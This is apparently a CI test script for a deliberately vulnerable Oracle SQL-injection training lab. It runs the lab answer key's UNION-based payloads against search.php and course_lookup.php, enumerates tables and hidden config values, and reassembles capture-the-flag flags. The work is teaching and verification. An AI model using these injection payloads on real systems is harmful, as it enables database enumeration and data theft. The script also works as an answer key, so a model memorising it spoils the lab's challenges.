#!/usr/bin/env python3
"""
Documentation payload test for OracleSecLab (LAB / CI ONLY).

Runs the exact SQL-injection payloads printed in docs/ANSWER_KEY.md and
docs/ORACLE_PAYLOAD_CHEATSHEET.md against a running stack, so the walkthrough
and the cheatsheet cannot silently drift from the application. For every
payload it checks two things:

  * the payload appears verbatim (whitespace-normalised) in the named doc, so
    the test and the docs cannot diverge without one of them failing, and
  * the application behaves as the doc claims: the injection runs, returns the
    expected data, errors on a bad column count, or yields the flag.

It also assembles Flag 1 from the three documented fragment payloads. No flag
value is hard-coded, so the test stays correct under RANDOMIZE_FLAGS=1.

Usage (defaults target a local `docker compose up` stack):
  python tests/e2e_docs.py
Environment overrides: TARGET_BASE, STUDENT_USER, STUDENT_PASS.
"""
from __future__ import annotations

import base64
import html
import json
import os
import re
import sys
import time
from pathlib import Path

import requests

TARGET = os.environ.get("TARGET_BASE", "http://localhost:8080/dbs401-oracle-app").rstrip("/")
STUDENT_USER = os.environ.get("STUDENT_USER", "student1")
STUDENT_PASS = os.environ.get("STUDENT_PASS", "Student@123")
TIMEOUT = 15
FLAG_RE = re.compile(r"DBS401\{[^}]+\}")

DOCS = Path(__file__).resolve().parent.parent / "docs"
A = "ANSWER_KEY.md"
C = "ORACLE_PAYLOAD_CHEATSHEET.md"
RAW = {name: (DOCS / name).read_text(encoding="utf-8") for name in (A, C)}
NORM = {name: re.sub(r"\s+", " ", text) for name, text in RAW.items()}


def log(msg: str) -> None:
    print(msg, flush=True)


# ---- HTTP helpers ------------------------------------------------------------

def login(session: requests.Session) -> bool:
    r = session.post(f"{TARGET}/login.php", data={"username": STUDENT_USER, "password": STUDENT_PASS},
                     allow_redirects=True, timeout=TIMEOUT)
    return r.status_code == 200 and "Invalid username" not in r.text


def wait_for_stack(max_seconds: int = 900) -> None:
    log(f"[*] Waiting for stack at {TARGET} (up to {max_seconds}s) ...")
    deadline = time.time() + max_seconds
    while time.time() < deadline:
        try:
            if login(requests.Session()):
                log("[+] Stack is up and seeded.")
                return
        except requests.RequestException:
            pass
        time.sleep(5)
    raise SystemExit("[FATAL] Stack did not become ready in time.")


def search(session: requests.Session, payload: str) -> str:
    r = session.get(f"{TARGET}/search.php", params={"q": payload}, timeout=TIMEOUT)
    r.raise_for_status()
    return r.text


def course(session: requests.Session, payload: str) -> str:
    r = session.get(f"{TARGET}/course_lookup.php", params={"code": payload}, timeout=TIMEOUT)
    r.raise_for_status()
    return html.unescape(r.text)


def errored(resp: str) -> bool:
    # search.php renders the blacklist / length / SQL-failure message here.
    return "alert alert-warning" in resp


def cells(resp: str) -> list[str]:
    return [html.unescape(c.strip()) for c in re.findall(r"<td>(.*?)</td>", resp, re.S) if c.strip()]


def norm(s: str) -> str:
    return re.sub(r"\s+", " ", s).strip()


# ---- payload tables (must match the docs verbatim after whitespace collapse) -

# (payload, doc, expect). expect is one of:
#   ("error",)        -> the query must be rejected (blacklist / wrong column count / syntax)
#   ("ok",)           -> the query must execute cleanly (row may be all-NULL)
#   ("rows", token)   -> must return a row; if token is set, some cell must contain it
SEARCH_PAYLOADS = [
    ("'", None, ("error",)),
    ("zzz%') UNION SELECT NULL FROM DUAL--", C, ("error",)),
    ("zzz%') UNION SELECT NULL,NULL,NULL FROM DUAL--", C, ("ok",)),
    ("zzz%') UNION SELECT 1,'test',NULL FROM DUAL--", C, ("rows", "test")),
    ("zzz%') UNION SELECT 1,USER,NULL FROM DUAL--", A, ("rows", "DBS401_USER")),
    ("zzz%') UNION SELECT NULL,BANNER,NULL FROM V$VERSION WHERE ROWNUM=1--", C, ("rows", "Oracle")),
    ("zzz%') UNION SELECT 1,ORA_DATABASE_NAME,NULL FROM DUAL--", C, ("rows", None)),
    ("zzz%') UNION SELECT ROWNUM,table_name,NULL FROM USER_TABLES WHERE ROWNUM<=5--", A, ("rows", "AUDIT_LOGS")),
    ("zzz%') UNION SELECT ROWNUM,table_name,NULL FROM USER_TABLES WHERE table_name NOT IN ('USERS','STUDENTS','COURSES','ENROLLMENTS','AUDIT_LOGS') AND ROWNUM<=10--", A, ("rows", "FLAGS")),
    ("zzz%') UNION SELECT 1,column_name,data_type FROM USER_TAB_COLUMNS WHERE table_name='CONFIG_STORE'--", C, ("rows", "CONFIG_KEY")),
    ("zzz%') UNION SELECT 1,'hello'||'world',NULL FROM DUAL--", C, ("rows", "helloworld")),
    ("zzz%') UNION SELECT 1,config_key,config_value FROM CONFIG_STORE WHERE is_public=0--", A, ("rows", "update_url")),
    ("zzz%') UNION SELECT 1,config_value,config_key FROM CONFIG_STORE WHERE config_key='app_version'--", A, ("rows", "3.1.0")),
]

# (payload, doc, expect). expect is ("contains", substring) or ("flag",).
COURSE_PAYLOADS = [
    ("DBS401", None, ("contains", "Database Security")),
    ("DBS401'", C, ("contains", "Lookup error.")),
    ("zzz' OR course_code='DBS401", C, ("contains", "Database Security")),
    ("zzz' UNION SELECT table_name FROM USER_TABLES WHERE table_name LIKE '%VAULT%'--", C, ("contains", "PLSQL_VAULT")),
    ("zzz' UNION SELECT LISTAGG(label,',') WITHIN GROUP (ORDER BY label) FROM PLSQL_VAULT--", C, ("contains", "CHALLENGE_4,DECOY")),
    ("zzz' UNION SELECT secret_flag FROM PLSQL_VAULT--", C, ("contains", "Ambiguous result (more than one row).")),
    ("zzz' UNION SELECT secret_flag FROM PLSQL_VAULT WHERE label='CHALLENGE_4'--", C, ("flag",)),
]

# Documented Flag 1 fragment payloads (ANSWER_KEY), assembled to prove they work.
FRAG_A = "zzz%') UNION SELECT 1,flag_part,flag_code FROM FLAGS WHERE flag_code='FL1_PART_A' AND is_active=1--"
FRAG_B = "zzz%') UNION SELECT log_id,metadata_note,action FROM AUDIT_LOGS WHERE action='SYSTEM_AUDIT_CHECK'--"
FRAG_C = "zzz%') UNION SELECT 1,config_value,config_key FROM CONFIG_STORE WHERE config_key='sys_alpha_marker'--"


def assert_in_doc(payload: str, doc: str | None) -> None:
    if doc is None:
        return
    if norm(payload) not in NORM[doc]:
        raise AssertionError(f"payload not found verbatim in {doc}: {payload!r}")


def pick(resp: str, pattern: str) -> str:
    for c in cells(resp):
        if re.search(pattern, c):
            return c
    raise AssertionError(f"no cell matched {pattern!r}; cells={cells(resp)!r}")


# ---- checks ------------------------------------------------------------------

def check_static_regressions() -> None:
    """Guard against the old, broken payload forms creeping back in."""
    log("[*] Docs: checking the broken payload forms are gone ...")
    bad = [
        "WHERE '1'='1",                                    # the old boolean tail (no %') breakout)
        "config_key IN ('update_url'",                     # blocked recon (contains UPDATE)
        "' UNION SELECT NULL,NULL,NULL FROM DUAL WHERE",   # old column-count probe
    ]
    for name in (A, C):
        for frag in bad:
            assert frag not in RAW[name], f"{name} still contains an obsolete payload form: {frag!r}"
    log("[+] No obsolete payload forms remain.")


def check_search(session: requests.Session) -> None:
    log("[*] Docs: running the documented search.php payloads ...")
    for payload, doc, expect in SEARCH_PAYLOADS:
        assert_in_doc(payload, doc)
        resp = search(session, payload)
        kind = expect[0]
        if kind == "error":
            assert errored(resp), f"expected an error, got rows: {payload!r}"
        elif kind == "ok":
            assert not errored(resp), f"expected clean execution, got an error: {payload!r}"
        elif kind == "rows":
            assert not errored(resp), f"expected rows, got an error: {payload!r}"
            got = cells(resp)
            assert got, f"expected rows, got none: {payload!r}"
            token = expect[1]
            if token is not None:
                assert any(token in c for c in got), \
                    f"{payload!r} did not return {token!r}; cells={got!r}"
    log(f"[+] {len(SEARCH_PAYLOADS)} search payloads behaved as documented.")


def check_course(session: requests.Session) -> None:
    log("[*] Docs: running the documented course_lookup.php payloads ...")
    for payload, doc, expect in COURSE_PAYLOADS:
        assert_in_doc(payload, doc)
        resp = course(session, payload)
        if expect[0] == "flag":
            assert FLAG_RE.search(resp), f"expected a flag, got: {payload!r}"
        else:
            assert expect[1] in resp, f"{payload!r} did not yield {expect[1]!r}"
    log(f"[+] {len(COURSE_PAYLOADS)} course_lookup payloads behaved as documented.")


def check_flag1_assembly(session: requests.Session) -> None:
    log("[*] Docs: assembling Flag 1 from the documented fragment payloads ...")
    for p in (FRAG_A, FRAG_B, FRAG_C):
        assert_in_doc(p, A)
    part_a = pick(search(session, FRAG_A), r"^[0-9A-Fa-f]{10,}$")
    meta = pick(search(session, FRAG_B), r'"fragment"')
    part_c = pick(search(session, FRAG_C), r"^[A-Za-z0-9+/=]{6,}$")

    a = bytes.fromhex(part_a).decode()
    b = json.loads(meta)["fragment"][::-1]
    c = base64.b64decode(part_c).decode()
    flag = a + b + c
    log(f"    part A (hex)     -> {a}")
    log(f"    part B (reverse) -> {b}")
    log(f"    part C (base64)  -> {c}")
    assert FLAG_RE.fullmatch(flag), f"assembled flag malformed: {flag!r}"
    log(f"[+] Documented Challenge 1 payloads assemble: {flag}")


def main() -> int:
    wait_for_stack()
    session = requests.Session()
    if not login(session):
        raise SystemExit("[FATAL] student login failed")

    checks = (
        ("Docs: no obsolete payloads", check_static_regressions),
        ("Docs: search.php payloads", lambda: check_search(session)),
        ("Docs: course_lookup payloads", lambda: check_course(session)),
        ("Docs: Flag 1 assembly", lambda: check_flag1_assembly(session)),
    )
    results: dict[str, bool] = {}
    for name, fn in checks:
        try:
            fn()
            results[name] = True
        except Exception as e:  # noqa: BLE001
            results[name] = False
            log(f"[FAIL] {name}: {e}")

    log("\n================= DOC PAYLOAD RESULTS =================")
    for name, ok in results.items():
        log(f"  {name}: {'PASS' if ok else 'FAIL'}")
    log("======================================================")
    return 0 if all(results.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
